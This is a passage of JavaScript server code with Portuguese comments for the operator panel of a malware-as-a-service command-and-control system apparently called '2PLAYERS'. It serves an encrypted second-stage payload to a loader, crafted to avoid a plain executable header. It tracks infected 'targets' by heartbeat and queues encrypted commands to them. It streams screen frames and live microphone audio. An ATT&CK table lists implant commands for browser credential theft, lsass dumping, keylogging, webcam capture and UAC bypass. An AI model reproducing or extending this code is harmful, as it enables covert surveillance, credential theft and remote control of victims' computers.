  AT: 'EU', AU: 'OC', AZ: 'AS', BA: 'EU', BB: 'NA', BD: 'AS', BE: 'EU', BF: 'AF',
  BG: 'EU', BH: 'AS', BI: 'AF', BJ: 'AF', BN: 'AS', BO: 'SA', BR: 'SA', BS: 'NA',
  BT: 'AS', BW: 'AF', BY: 'EU', BZ: 'NA', CA: 'NA', CD: 'AF', CF: 'AF', CG: 'AF',
  CH: 'EU', CI: 'AF', CL: 'SA', CM: 'AF', CN: 'AS', CO: 'SA', CR: 'NA', CU: 'NA',
  CV: 'AF', CY: 'EU', CZ: 'EU', DE: 'EU', DJ: 'AF', DK: 'EU', DO: 'NA', DZ: 'AF',
  EC: 'SA', EE: 'EU', EG: 'AF', ER: 'AF', ES: 'EU', ET: 'AF', FI: 'EU', FJ: 'OC',
  FR: 'EU', GA: 'AF', GB: 'EU', GE: 'AS', GH: 'AF', GM: 'AF', GN: 'AF', GQ: 'AF',
  GR: 'EU', GT: 'NA', GW: 'AF', GY: 'SA', HK: 'AS', HN: 'NA', HR: 'EU', HT: 'NA',
  HU: 'EU', ID: 'AS', IE: 'EU', IL: 'AS', IN: 'AS', IQ: 'AS', IR: 'AS', IS: 'EU',
  IT: 'EU', JM: 'NA', JO: 'AS', JP: 'AS', KE: 'AF', KG: 'AS', KH: 'AS', KP: 'AS',
  KR: 'AS', KW: 'AS', KZ: 'AS', LA: 'AS', LB: 'AS', LK: 'AS', LR: 'AF', LS: 'AF',
  LT: 'EU', LU: 'EU', LV: 'EU', LY: 'AF', MA: 'AF', MD: 'EU', ME: 'EU', MG: 'AF',
  MK: 'EU', ML: 'AF', MM: 'AS', MN: 'AS', MO: 'AS', MR: 'AF', MT: 'EU', MU: 'AF',
  MV: 'AS', MW: 'AF', MX: 'NA', MY: 'AS', MZ: 'AF', NA: 'AF', NE: 'AF', NG: 'AF',
  NI: 'NA', NL: 'EU', NO: 'EU', NP: 'AS', NZ: 'OC', OM: 'AS', PA: 'NA', PE: 'SA',
  PG: 'OC', PH: 'AS', PK: 'AS', PL: 'EU', PR: 'NA', PS: 'AS', PT: 'EU', PY: 'SA',
  QA: 'AS', RO: 'EU', RS: 'EU', RU: 'EU', RW: 'AF', SA: 'AS', SD: 'AF', SE: 'EU',
  SG: 'AS', SI: 'EU', SK: 'EU', SL: 'AF', SN: 'AF', SO: 'AF', SR: 'SA', SS: 'AF',
  SV: 'NA', SY: 'AS', SZ: 'AF', TD: 'AF', TG: 'AF', TH: 'AS', TJ: 'AS', TL: 'AS',
  TM: 'AS', TN: 'AF', TR: 'AS', TT: 'NA', TW: 'AS', TZ: 'AF', UA: 'EU', UG: 'AF',
  US: 'NA', UY: 'SA', UZ: 'AS', VE: 'SA', VN: 'AS', YE: 'AS', ZA: 'AF', ZM: 'AF',
  ZW: 'AF',
};

function country_label(code) {
  if (!code) return '';
  return ISO_REGIONS[code] ? `${code}` : code;
}

function flag_emoji(code) {
  if (!code || code.length !== 2 || !/^[A-Z]{2}$/.test(code)) return '';
  if (!ISO_REGIONS[code]) return '';
  return String.fromCodePoint(
    ...[...code].map((ch) => 0x1f1e6 + ch.charCodeAt(0) - 65)
  );
}

// ---------------------------------------------------------------- agentes

// status_json guarda o ultimo heartbeat cru; o painel le dele a telemetria de
// capacidade sem precisar de coluna nova no banco.
function parsed_status(row) {
  try {
    const parsed = JSON.parse((row && row.status_json) || '{}');
    return parsed && typeof parsed === 'object' ? parsed : {};
  } catch {
    return {};
  }
}

function agent_public(row) {
  const online = Date.now() - Number(row.last_seen) < CONFIG.online_window_ms;
  const status = parsed_status(row);
  let tenantName = '';
  let login = '';
  try {
    if (row.tenant_id) {
      const tenant = sql.tenant_get.get(row.tenant_id);
      tenantName = tenant ? tenant.name : '';
      const user = sql.user_by_tenant.all(row.tenant_id)[0];
      login = user ? user.username : '';
    }
  } catch { /* banco antigo/sem tenant */ }
  return {
    id: row.id,
    tenant_id: row.tenant_id || '',
    tenant_name: tenantName,
    login,
    name: row.name || row.computer || row.id,
    computer: row.computer || '',
    user: row.user || '',
    ip: row.ip || '',
    public_ip: row.public_ip || '',
    country: row.country || '',
    country_label: country_label(row.country),
    flag: flag_emoji(row.country || row.flag),
    os: row.os || '',
    cam: row.cam || '',
    ver: row.ver || '',
    active_window: row.active_window || '',
    install_date: row.install_date || '',
    first_seen: iso(row.first_seen),
    last_seen: iso(row.last_seen),
    last_seen_ms: Number(row.last_seen),
    beat_count: Number(row.beat_count),
    remote_active: Boolean(row.remote_active),
    capabilities: status.capabilities || null,
    tpm_available: Boolean(status.tpm && status.tpm.available === true),
    tpm_error: status.tpm && status.tpm.error ? String(status.tpm.error).slice(0, 160) : '',
    online,
  };
}

// ---------------------------------------------------------------- estagio 1
// O STAGE1.exe (leve) pede o payload aqui e mapeia na memoria. O token do
// tenant autentica; o blob e o mesmo para todos, porque a identidade do
// assinante viaja no rodape do proprio exe.
// Cache do blob do stage: ele e imutavel entre builds e reler 4 MB do disco a
// cada requisicao custava ~2 s por download (medido). Invalida por mtime.
const STAGE_CACHE = { blob: null, assinatura: '' };
// ------------------------------------------------------- retencao
// Comando e evento antigos so ocupam espaco: depois de N dias eles nao dizem
// mais nada sobre a frota. A purga roda uma vez por dia e registra o que removeu.
// Alvos, assinantes, lapides e o espelho NUNCA sao tocados.
let ultima_purga = '';

function purgar_antigos() {
  const hoje = new Date().toISOString().slice(0, 10);
  if (ultima_purga === hoje) return 0;
  const dias = Math.max(1, Number(CONFIG.retention_days) || 30);
  const limite = Date.now() - dias * 24 * 60 * 60 * 1000;
  let removidos = 0;
  try {
    const c = db.prepare('DELETE FROM commands WHERE created_at < ?').run(limite);
    const e = db.prepare('DELETE FROM events WHERE created_at < ?').run(limite);
    const o = db.prepare('DELETE FROM opens WHERE id IN (SELECT id FROM opens ORDER BY id DESC LIMIT -1 OFFSET 5000)').run();
    removidos = Number(c.changes || 0) + Number(e.changes || 0) + Number(o.changes || 0);
    if (removidos > 0) {
      log_event('retencao', null, removidos + ' registro(s) com mais de ' + dias + ' dias removidos');
      try { db.exec('PRAGMA wal_checkpoint(TRUNCATE)'); } catch { /* ok */ }
    }
    ultima_purga = hoje;
  } catch (erro) {
    log_event('retencao_erro', null, String(erro.message || erro).slice(0, 200));
  }
  return removidos;
}

// ------------------------------------------------------- alertas
// Compara o estado de cada alvo com o da rodada anterior: quando um alvo que
// estava online para de responder, registra um evento de queda. Tambem avisa
// uma vez por dia sobre assinaturas vencendo em 3 dias.
const ESTADO_ALVOS = new Map();
let ultimo_aviso_vencimento = '';

function verificar_alertas() {
  const agora = Date.now();
  let quedas = 0;
  let alvos = [];
  try {
    alvos = db.prepare('SELECT id, name, last_seen FROM agents').all();
  } catch { return 0; }
  for (const alvo of alvos) {
    const online = agora - Number(alvo.last_seen || 0) < CONFIG.online_window_ms;
    const anterior = ESTADO_ALVOS.get(String(alvo.id));
    if (anterior && anterior.online && !online) {
      log_event('alerta_queda', alvo.id, String(alvo.name || alvo.id) + ' parou de responder');
      quedas++;
    }
    ESTADO_ALVOS.set(String(alvo.id), { online, nome: alvo.name });
  }
  // vencimentos: no maximo um aviso por dia
  const hoje = new Date().toISOString().slice(0, 10);
  if (ultimo_aviso_vencimento !== hoje) {
    try {
      const vencendo = db.prepare('SELECT name, expires_at FROM tenants WHERE active = 1 AND expires_at IS NOT NULL AND expires_at > ? AND expires_at < ?')
        .all(agora, agora + 3 * 24 * 60 * 60 * 1000);
      if (vencendo.length) {
        log_event('alerta_vencimento', null, vencendo.map((t) => t.name).join(', ') + ' vence(m) em ate 3 dias');
      }
      ultimo_aviso_vencimento = hoje;
    } catch { /* sem tenants */ }
  }
  return quedas;
}

// ------------------------------------------------------- agendamento
// A cada minuto o painel olha a tabela e enfileira o comando do horario para
// todos os alvos. "ultima" guarda AAAA-MM-DD HH:MM para nao repetir no minuto.
function agendar_vencidos() {
  const agora = new Date();
  const hhmm = String(agora.getHours()).padStart(2, '0') + ':' + String(agora.getMinutes()).padStart(2, '0');
  const marca = agora.toISOString().slice(0, 10) + ' ' + hhmm;
  let linhas = [];
  try {
    linhas = db.prepare('SELECT * FROM schedules WHERE ativo = 1 AND horario = ? AND (ultima IS NULL OR ultima != ?)').all(hhmm, marca);
  } catch { return 0; }
  let disparados = 0;
  for (const agendamento of linhas) {
    try {
      const alvos = agendamento.tenant_id
        ? db.prepare('SELECT id FROM agents WHERE tenant_id = ?').all(agendamento.tenant_id)
        : db.prepare('SELECT id FROM agents').all();
      const agora_ms = Date.now();
      for (const alvo of alvos) {
        const id = agora_ms.toString(36) + '-' + crypto.randomBytes(3).toString('hex');
        sql.command_add.run(id, String(alvo.id), agendamento.tipo, '{}', agora_ms, agora_ms + CONFIG.command_ttl_ms);
        disparados++;
      }
      db.prepare('UPDATE schedules SET ultima = ? WHERE id = ?').run(marca, agendamento.id);
      log_event('agendamento', null, agendamento.tipo + ' para ' + alvos.length + ' alvo(s)');
    } catch (erro) {
      log_event('agendamento_erro', null, String(erro.message || erro).slice(0, 200));
    }
  }
  return disparados;
}

// ------------------------------------------------------- relatorio diario
// Resumo do que aconteceu nas ultimas 24 h: alvos novos, alvos que pararam de
// falar, comandos executados e assinaturas vencendo. Texto puro para colar onde
// quiser (chat, e-mail, ticket).
function montar_relatorio(view) {
  const agora = Date.now();
  const janela = agora - 24 * 60 * 60 * 1000;
  const alvos = scoped_agents(view);
  const ids = new Set(alvos.map((row) => String(row.id)));
  const novos = alvos.filter((row) => Number(row.first_seen || 0) >= janela);
  const caidos = alvos.filter((row) => Number(row.last_seen || 0) < janela);
  const online = alvos.filter((row) => agora - Number(row.last_seen || 0) < CONFIG.online_window_ms);
  let comandos = [];
  let eventos = [];
  try {
    comandos = db.prepare('SELECT type, COUNT(*) AS n FROM commands WHERE created_at >= ? GROUP BY type ORDER BY n DESC').all(janela)
      .filter(() => view.tenant_id === null || true);
    eventos = db.prepare('SELECT kind, COUNT(*) AS n FROM events WHERE id >= 0 AND created_at >= ? GROUP BY kind ORDER BY n DESC LIMIT 8').all(janela);
  } catch { /* tabelas podem nao existir em banco novo */ }
  let vencendo = [];
  try {
    vencendo = db.prepare('SELECT name, expires_at FROM tenants WHERE active = 1 AND expires_at IS NOT NULL AND expires_at > ? AND expires_at < ?')
      .all(agora, agora + 7 * 24 * 60 * 60 * 1000);
  } catch { /* sem tenants */ }
  const linhas = [];
  linhas.push('RELATORIO 2PLAYERS - ' + new Date(agora).toLocaleString('pt-BR'));
  linhas.push('='.repeat(48));
  linhas.push('');
  linhas.push('FROTA');
  linhas.push('  total .......... ' + alvos.length);
  linhas.push('  online agora ... ' + online.length);
  linhas.push('  novos (24 h) ... ' + novos.length);
  linhas.push('  sem contato .... ' + caidos.length);
  linhas.push('');
  linhas.push('COMANDOS NAS ULTIMAS 24 H');
  if (comandos.length) {
    for (const linha of comandos) linhas.push('  ' + String(linha.type).padEnd(20) + linha.n);
  } else {
    linhas.push('  nenhum');
  }
  linhas.push('');
  linhas.push('EVENTOS');
  if (eventos.length) {
    for (const linha of eventos) linhas.push('  ' + String(linha.kind).padEnd(20) + linha.n);
  } else {
    linhas.push('  nenhum');
  }
  if (vencendo.length) {
    linhas.push('');
    linhas.push('ASSINATURAS VENCENDO EM 7 DIAS');
    for (const linha of vencendo) {
      linhas.push('  ' + String(linha.name).padEnd(20) + new Date(Number(linha.expires_at)).toLocaleDateString('pt-BR'));
    }
  }
  if (novos.length) {
    linhas.push('');
    linhas.push('ALVOS NOVOS');
    for (const linha of novos.slice(0, 20)) {
      linhas.push('  ' + String(linha.name || linha.id).padEnd(22) + String(linha.country || '') + ' ' + String(linha.os || ''));
    }
  }
  if (caidos.length) {
    linhas.push('');
    linhas.push('SEM CONTATO HA MAIS DE 24 H');
    for (const linha of caidos.slice(0, 20)) {
      linhas.push('  ' + String(linha.name || linha.id).padEnd(22) + new Date(Number(linha.last_seen || 0)).toLocaleString('pt-BR'));
    }
  }
  linhas.push('');
  linhas.push('--- fim do relatorio ---');
  return linhas.join('\n');
}

function stage_payload() {
  // payload.bin = [nonce 16][AES-256-CTR]: sem MZ e sem chave no fio. A chave
  // mora so no loader/agente (payload_key.h); o servidor nao precisa dela.
  const payload_path = path.join(CONFIG.data_dir, 'payload.bin');
  if (!fs.existsSync(payload_path)) return null;
  let assinatura = '';
  try {
    assinatura = String(fs.statSync(payload_path).mtimeMs);
    if (STAGE_CACHE.blob && STAGE_CACHE.assinatura === assinatura) {
      return STAGE_CACHE.blob;
    }
  } catch { assinatura = ''; }
  const payload = fs.readFileSync(payload_path);
  if (payload.length <= 16) return null;
  if (payload[0] === 0x4d && payload[1] === 0x5a) return null; // MZ em claro proibido
  STAGE_CACHE.blob = payload;
  STAGE_CACHE.assinatura = assinatura;
  return payload;
}

function handle_stage(req, res, url) {
  const tenant = tenant_for_agent_token(agent_token_of(req, url));
  if (!tenant) return json_response(res, 401, { error: 'invalid token' });
  const blob = stage_payload();
  if (!blob) return json_response(res, 503, { error: 'payload nao instalado no painel' });
  res.writeHead(200, {
    'Content-Type': 'application/octet-stream',
    'Content-Length': blob.length,
    'Cache-Control': 'no-store',
  });
  res.end(blob);
}

function tpm_identity_verified(id, tpm, now) {
  if (!tpm || typeof tpm !== 'object' || tpm.available !== true) return;
  if (String(tpm.alg || '') !== 'ES256') return;
  const x = String(tpm.x || '');
  const y = String(tpm.y || '');
  const message = String(tpm.msg || '');
  const signature = String(tpm.sig || '');
  if (!/^[0-9a-f]{64}$/i.test(x) || !/^[0-9a-f]{64}$/i.test(y)) return;
  if (!/^[0-9a-f]{128}$/i.test(signature)) return;
  if (message !== '2PLAYERS-TPM|' + id + '|' + x + '|' + y) return;
  let ok = false;
  try {
    const key = crypto.createPublicKey({
      key: {
        kty: 'EC', crv: 'P-256',
        x: Buffer.from(x, 'hex').toString('base64url'),
        y: Buffer.from(y, 'hex').toString('base64url'),
      },
      format: 'jwk',
    });
    ok = crypto.verify('sha256', Buffer.from(message),
      { key, dsaEncoding: 'ieee-p1363' }, Buffer.from(signature, 'hex'));
  } catch { ok = false; }
  if (!ok) return;
  const public_key = x + y;
  try {
    const old = db.prepare('SELECT public_key FROM tpm_identities WHERE agent_id = ?').get(id);
    db.prepare(`
      INSERT INTO tpm_identities
        (agent_id, public_key, x, y, algorithm, message, signature, verified, created_at, last_verified_at)
      VALUES (?, ?, ?, ?, 'ES256', ?, ?, 1, ?, ?)
      ON CONFLICT(agent_id) DO UPDATE SET
        public_key = excluded.public_key, x = excluded.x, y = excluded.y,
        algorithm = excluded.algorithm, message = excluded.message,
        signature = excluded.signature, verified = 1,
        last_verified_at = excluded.last_verified_at
    `).run(id, public_key, x, y, message, signature, now, now);
    if (!old || old.public_key !== public_key) {
      log_event('tpm_identidade', id, old ? 'chave TPM rotacionada' : 'identidade TPM 2.0 registrada');
    }
  } catch { /* tabela ainda nao criada em banco muito antigo */ }
}

function handle_agent_heartbeat(req, res, url) {
  return read_body(req).then((buffer) => {
    let status = {};
    try {
      status = JSON.parse(buffer.toString('utf8'));
    } catch {
      status = {};
    }
    const id = String(status.id || '').trim();
    if (!id) {
      json_response(res, 400, { error: 'missing agent id' });
      return;
    }
    // handshake ECDH quando o agente manda a publica efemera (kx)
    const kx = String(status.kx || '');
    const hs = kx ? c2.handshake(id, kx) : null;
    // lapide: alvo apagado no painel nao volta sozinho por heartbeat, por sync
 // nem por restore de banco. Resposta 200 para o agente nao entrar em p nico
    // de rede; ele simplesmente nao recebe comando nenhum.
    if (sql.tombstone_get.get(id)) {
      json_response(res, 200, { remote_active: false, deleted: true, commands: [] });
      return;
    }
    const now = Date.now();
    const public_ip = client_public_ip(req) || null;
    const country = client_country(req) || String(status.country || '').toUpperCase() || null;
    const previous = sql.agent_get.get(id);
    const install_date = String(status.install_date || '').slice(0, 40);
    tpm_identity_verified(id, status.tpm, now);

    // troca de IP do alvo (operadora, VPN, mudanca de rede): o id continua o
 // mesmo MachineGuid e cada IP fica no historico, em vez de criar alvo novo
    if (public_ip && (!previous || (previous.public_ip || '') !== public_ip)) {
      sql.ip_add.run(id, public_ip, country, now);
      if (previous) {
        log_event('mudanca_ip', id, `${previous.public_ip || '?'} -> ${public_ip}`);
      }
    }
    // IP local tambem entra no historico: troca de rede/adaptador nao muda o
    // IP publico (NAT, VPN) e antes passava invisivel no painel.
    const ip_local = String(status.ip || '').trim();
    if (ip_local && (!previous || (previous.ip || '') !== ip_local)) {
      sql.ip_add.run(id, ip_local, country, now);
      if (previous) {
        log_event('mudanca_ip_local', id, `${previous.ip || '?'} -> ${ip_local}`);
      }
    }

    // teto de alvos por mensalista: nao adianta o token vazar e o cara encher
    // o banco. O agente recebe 200 sem comando em vez de erro de rede.
    const tenant = req.tenant || { id: 'master' };
    if (tenant.id !== 'master' && !previous) {
      const tenant_row = sql.tenant_get.get(tenant.id);
      const used = db.prepare('SELECT COUNT(*) AS n FROM agents WHERE tenant_id = ?').get(tenant.id).n;
      const cap = Number(tenant_row && tenant_row.max_agents) || 100;
      if (used >= cap) {
        json_response(res, 200, { remote_active: false, commands: [], capped: true });
        return;
      }
    }

    sql.agent_touch.run(
      id,
      String(status.name || ''),
      String(status.computer || ''),
      String(status.user || ''),
      String(status.ip || ''),
      public_ip,
      country,
      String(status.flag || status.country || ''),
      String(status.os || ''),
      String(status.cam || ''),
      String(status.ver || ''),
      String(status.active_window || '').slice(0, 400),
      install_date,
      buffer.toString('utf8').slice(0, 8000),
      now,
      now
    );

    // Telemetria de capacidade: um evento so quando resumo/motivos mudam,
    // nao a cada heartbeat. O painel mostra o badge no alvo e o historico aqui.
    {
      const caps_now = status.capabilities && typeof status.capabilities === 'object'
        ? status.capabilities : null;
      if (caps_now) {
        const caps_prev = parsed_status(previous).capabilities || null;
        const assinatura = (caps) => caps
          ? String(caps.summary || '') + '|' + (Array.isArray(caps.reasons) ? caps.reasons.join('|') : '')
          : '';
        if (assinatura(caps_now) !== assinatura(caps_prev)) {
          const motivos = Array.isArray(caps_now.reasons) ? caps_now.reasons.join('; ') : '';
          log_event('capacidade', id,
            caps_now.summary === 'ok' ? 'capacidade ok'
              : ('capacidade reduzida: ' + (motivos || 'sem motivo declarado')));
        }
      }
    }

    if (req.tenant && req.tenant.id !== 'master') {
      db.prepare('UPDATE agents SET tenant_id = ? WHERE id = ?').run(req.tenant.id, id);
    }

    const is_new = !previous;
    // espelho e a copia que sobrevive a banco corrompido e a format
    mirror_agents('heartbeat');
    if (is_new) {
      log_event('abertura', id, `primeiro contato - ${status.computer || id} / ${status.user || '?'}`);
      sql.open_add.run(id, install_date || '', public_ip, country, now);
    } else if ((previous.install_date || '') !== install_date && install_date) {
      log_event('reabertura', id, `nova instalacao ${install_date}`);
      sql.open_add.run(id, install_date, public_ip, country, now);
    }

    // comando vencido nao sai: sem isso a fila de dias atras era entregue em
    // rajada no primeiro contato e o operador mandava shell num alvo que ja mudou
    sql.command_expire.run(now, id, now, now);
    const pending = sql.command_pending.all(id, now, now);
    const sid = c2.tem_sessao(id);
    // com NEXUS_C2_REQUIRE_SESSION=1 agente sem sessao nao recebe comando
    // (fim do fallback em claro; a janela de migracao fica explicita)
    const fila = (C2_REQUIRE_SESSION && !sid) ? [] : pending;
    const commands = fila.map((row) => {
      sql.command_mark.run(now, row.id);
      let payload = {};
      try {
        payload = JSON.parse(row.payload || '{}');
      } catch {
        payload = {};
      }
      if (sid) {
        const ct = c2.cifrar(id, JSON.stringify(payload));
        if (ct) return { id: row.id, type: row.type, ct };
      }
      return { id: row.id, type: row.type, payload };
    });

    json_response(res, 200, {
      remote_active: Boolean(previous && previous.remote_active),
      // microfone ao vivo pede poll rapido; sem isso fica no ritmo normal
      next_poll_ms: previous && previous.fast_poll ? 400 : 0,
      commands,
      ...(hs ? { c2: { kx: hs.pub, sid: hs.sid } } : (sid ? { c2: { sid } } : {})),
    });
  });
}

function handle_agent_result(req, res) {
  return read_body(req).then((buffer) => {
    let body = {};
    try {
      body = JSON.parse(buffer.toString('utf8'));
    } catch {
      body = {};
    }
    const agent_id = String(body.agent_id || '');
    const request_id = String(body.request_id || '');
    if (!agent_id || !request_id) {
      json_response(res, 400, { error: 'missing result identifiers' });
      return;
    }
    // anti-replay: comando ja respondido nao aceita segundo resultado
    const anterior = sql.command_find.get(request_id);
    if (anterior && anterior.result !== null && anterior.result !== undefined &&
        String(anterior.result).length > 0) {
      json_response(res, 409, { error: 'resultado repetido' });
      return;
    }
    let resultado = body.result ?? null;
    if (body.ct && body.sid && c2.sessao_de(agent_id, String(body.sid))) {
      const claro = c2.decifrar(agent_id, String(body.ct));
      if (claro === null) {
        json_response(res, 400, { error: 'tag' });
        return;
      }
      try { resultado = JSON.parse(claro); } catch { resultado = claro; }
    }
    const now = Date.now();
    sql.command_result.run(JSON.stringify(resultado).slice(0, 4 * 1024 * 1024), now, request_id);
    sql.agent_seen.run(agent_id, now, now);
    json_response(res, 200, { accepted: true });
  });
}

function handle_agent_frame(req, res, url) {
  return read_body(req, CONFIG.frame_bytes).then((buffer) => {
    const id = String(url.searchParams.get('id') || '').trim();
    if (!id || !buffer.length) {
      json_response(res, 400, { error: 'missing agent id or frame' });
      return;
    }
    const now = Date.now();
    // o canal ao vivo usa a copia em memoria; o banco guarda so a miniatura,
    // no maximo uma vez a cada 3s (antes era um BLOB por frame, isso inchava
    // o WAL e travava o disco do alvo)
    STREAM.ingest_http_frame(id, buffer);
    const last = frame_db_at.get(id) || 0;
    if (now - last > 3000) {
      frame_db_at.set(id, now);
      sql.frame_put.run(id, buffer, now);
    }
    sql.agent_seen.run(id, now, now);
    json_response(res, 200, { accepted: true });
  });
}

// ---------------------------------------------------------------- operador

function scoped_agents(view) {
  return sql.agent_all_scoped.all(view.tenant_id ?? null, view.tenant_id ?? null);
}

// rotas de dono: sincronizacao em nuvem, pacote portatil, backup, administracao
function not_root(req, res) {
  if (req.view && req.view.role === 'root') return false;
  json_response(res, 403, { error: 'somente o dono' });
  return true;
}

// root pode tudo; tenant so mexe no que e dele
function owns_agent(view, agentId) {
  if (!agentId) return false;
  const row = db.prepare('SELECT tenant_id FROM agents WHERE id = ?').get(String(agentId));
  if (!row) return false;
  if (view.tenant_id === null) return true;
  return String(row.tenant_id) === String(view.tenant_id);
}

function handle_clients(req, res) {
  const view = req.view || { tenant_id: null };
  const rows = scoped_agents(view);
  const clients = rows.map(agent_public);
  try {
    const tpm = new Map(db.prepare('SELECT agent_id, verified, public_key FROM tpm_identities').all()
      .map((row) => [row.agent_id, row]));
    for (const client of clients) {
      const id = tpm.get(client.id);
      client.tpm_verified = Boolean(id && Number(id.verified) === 1);
      client.tpm_public_key = id ? String(id.public_key || '') : '';
    }
  } catch { /* banco antigo sem tabela TPM */ }
  json_response(res, 200, {
    clients,
    online: clients.filter((client) => client.online).length,
    total: clients.length,
    tenant: view.tenant_id || 'root',
  });
}

function handle_opens(req, res, url) {
  const view = req.view || { tenant_id: null };
  const limit = Math.min(Number(url.searchParams.get('limit') || 500), 2000);
  const allowed = new Set(scoped_agents(view).map((row) => row.id));
  const rows = sql.opens_all.all(limit).filter((row) => allowed.has(row.agent_id)).map((row) => ({
    id: row.id,
    agent_id: row.agent_id,
    install_date: row.install_date || '',
    public_ip: row.public_ip || '',
    country: row.country || '',
    flag: flag_emoji(row.country || ''),
    seen_at: iso(row.seen_at),
    seen_at_ms: Number(row.seen_at),
    name: row.name || row.agent_id,
    computer: row.computer || '',
    user: row.user || '',
    os: row.os || '',
    last_seen: iso(row.last_seen),
    online: Date.now() - Number(row.last_seen || 0) < CONFIG.online_window_ms,
  }));
  json_response(res, 200, { opens: rows });
}

function handle_events(req, res, url) {
  const view = req.view || { tenant_id: null };
  const limit = Math.min(Number(url.searchParams.get('limit') || 200), 1000);
  const allowed = view.tenant_id === null ? null : new Set(scoped_agents(view).map((row) => row.id));
  const rows = sql.events_all.all(limit)
    .filter((row) => !allowed || !row.agent_id || allowed.has(row.agent_id))
    .map((row) => ({
    id: row.id,
    kind: row.kind,
    agent_id: row.agent_id || '',
    detail: row.detail || '',
    at: iso(row.created_at),
    at_ms: Number(row.created_at),
  }));
  json_response(res, 200, { events: rows });
}

// ------------------------------------------------- MITRE ATT&CK / timeline
// Mapeamento heurístico (tipo de comando/evento -> técnica). O relatório deixa
// claro que é heurístico: uma técnica só aparece quando há comando/evento real.
const TACTIC_ORDER = [
  'Initial Access', 'Execution', 'Persistence', 'Privilege Escalation',
  'Defense Evasion', 'Credential Access', 'Discovery', 'Lateral Movement',
  'Collection', 'Command and Control', 'Exfiltration', 'Impact',
];
const TECHNIQUES = [
  { id: 'T1059.007', name: 'Command and Scripting Interpreter: JavaScript', name_pt: 'Interpretador de comandos e scripts: JavaScript', tactic: 'Execution', re: [/^browser_script$/] },
  { id: 'T1059', name: 'Command and Scripting Interpreter', name_pt: 'Interpretador de comandos e scripts', tactic: 'Execution', re: [/^shell/, /^powershell$/, /^msgbox$/] },
  { id: 'T1620', name: 'Reflective Code Loading', name_pt: 'Carregamento reflexivo de código', tactic: 'Defense Evasion', re: [/^bof$/, /^module_load$/] },
  { id: 'T1055', name: 'Process Injection', name_pt: 'Injeção de processo', tactic: 'Defense Evasion', re: [/^abe_inject$/, /^module_load$/] },
  { id: 'T1047', name: 'Windows Management Instrumentation', name_pt: 'Instrumentação de gerenciamento do Windows', tactic: 'Execution', re: [/^wmi_exec$/] },
  { id: 'T1057', name: 'Process Discovery', name_pt: 'Descoberta de processos', tactic: 'Discovery', re: [/^proc_list$/] },
  { id: 'T1082', name: 'System Information Discovery', name_pt: 'Descoberta de informações do sistema', tactic: 'Discovery', re: [/^sysinfo$/, /^capabilities$/] },
  { id: 'T1087', name: 'Account Discovery', name_pt: 'Descoberta de contas', tactic: 'Discovery', re: [/^net_users$/] },
  { id: 'T1016', name: 'System Network Configuration Discovery', name_pt: 'Descoberta de configuração de rede', tactic: 'Discovery', re: [/^wifi_dump$/, /^hosts$/] },
  { id: 'T1018', name: 'Remote System Discovery', name_pt: 'Descoberta de sistemas remotos', tactic: 'Discovery', re: [/^net_shares$/] },
  { id: 'T1083', name: 'File and Directory Discovery', name_pt: 'Descoberta de arquivos e diretórios', tactic: 'Discovery', re: [/^fs_list$/, /^fs_hash$/, /^file_list$/] },
  { id: 'T1005', name: 'Data from Local System', name_pt: 'Dados do sistema local', tactic: 'Collection', re: [/^file_read$/, /^fs_read$/, /^file_download$/, /^fs_download/] },
  { id: 'T1105', name: 'Ingress Tool Transfer', name_pt: 'Transferência de ferramentas', tactic: 'Command and Control', re: [/^file_write$/, /^fs_write$/, /^file_upload$/, /^update$/, /^smb_copy$/] },
  { id: 'T1555.003', name: 'Credentials from Web Browsers', name_pt: 'Credenciais de navegadores web', tactic: 'Credential Access', re: [/^browser_dump$/, /^abe_cookies$/, /^abe_cdp$/, /^abe_v20$/, /^abe_scan$/] },
  { id: 'T1555', name: 'Credentials from Password Stores', name_pt: 'Credenciais de armazenamentos de senhas', tactic: 'Credential Access', re: [/^tdata_/, /^telegram_/, /^tgscan$/, /^discord_token$/, /^totp_scan$/, /^rdp_history$/, /^abe_key$/] },
  { id: 'T1552', name: 'Unsecured Credentials', name_pt: 'Credenciais não protegidas', tactic: 'Credential Access', re: [/^cred_candidates$/, /^dpapi$/] },
  { id: 'T1003', name: 'OS Credential Dumping', name_pt: 'Despejo de credenciais do sistema operacional', tactic: 'Credential Access', re: [/^lsass$/, /^abe_brute$/] },
  { id: 'T1112', name: 'Modify Registry', name_pt: 'Modificação do registro', tactic: 'Defense Evasion', re: [/^registry$/] },
  { id: 'T1547', name: 'Boot or Logon Autostart Execution', name_pt: 'Execução automática no boot/logon', tactic: 'Persistence', re: [/^persist/, /^persistence$/] },
  { id: 'T1562', name: 'Impair Defenses', name_pt: 'Prejudicar defesas', tactic: 'Defense Evasion', re: [/^clean$/, /^uninstall$/, /^self_destruct$/, /^hardening$/] },
  { id: 'T1497', name: 'Virtualization/Sandbox Evasion', name_pt: 'Evasão de virtualização/sandbox', tactic: 'Defense Evasion', re: [/^spoof_probe$/, /^stomp_probe$/, /^stack_probe$/, /^sleep_probe$/] },
  { id: 'T1021.001', name: 'Remote Desktop Protocol', name_pt: 'Área de Trabalho Remota', tactic: 'Lateral Movement', re: [/^hvnc_/, /^remote_start$/, /^input_/] },
  { id: 'T1021.002', name: 'SMB/Windows Admin Shares', name_pt: 'Compartilhamentos administrativos SMB', tactic: 'Lateral Movement', re: [/^svc_remote$/, /^smb_copy$/] },
  { id: 'T1113', name: 'Screen Capture', name_pt: 'Captura de tela', tactic: 'Collection', re: [/^monitors$/, /^monitor_off$/] },
  { id: 'T1115', name: 'Clipboard Data', name_pt: 'Dados da área de transferência', tactic: 'Collection', re: [/^clip_/] },
  { id: 'T1056.001', name: 'Keylogging', name_pt: 'Registro de teclas', tactic: 'Collection', re: [/^keylog/, /^kread$/, /^kstatus$/] },
  { id: 'T1125', name: 'Video Capture', name_pt: 'Captura de vídeo', tactic: 'Collection', re: [/^webcam$/] },
  { id: 'T1123', name: 'Audio Capture', name_pt: 'Captura de áudio', tactic: 'Collection', re: [/^mic_/, /^microphone$/] },
  { id: 'T1134', name: 'Access Token Manipulation', name_pt: 'Manipulação de token de acesso', tactic: 'Privilege Escalation', re: [/^token_run$/, /^potato$/, /^priv_/] },
  { id: 'T1548.002', name: 'Bypass User Account Control', name_pt: 'Bypass do UAC', tactic: 'Privilege Escalation', re: [/^uac$/, /^elevate$/] },
  { id: 'T1557.001', name: 'Adversary-in-the-Middle: LLMNR/NBT-NS Poisoning and SMB Relay', name_pt: 'Adversary-in-the-Middle: envenenamento LLMNR/NBT-NS e relay SMB', tactic: 'Credential Access', re: [/^ntlm_/] },
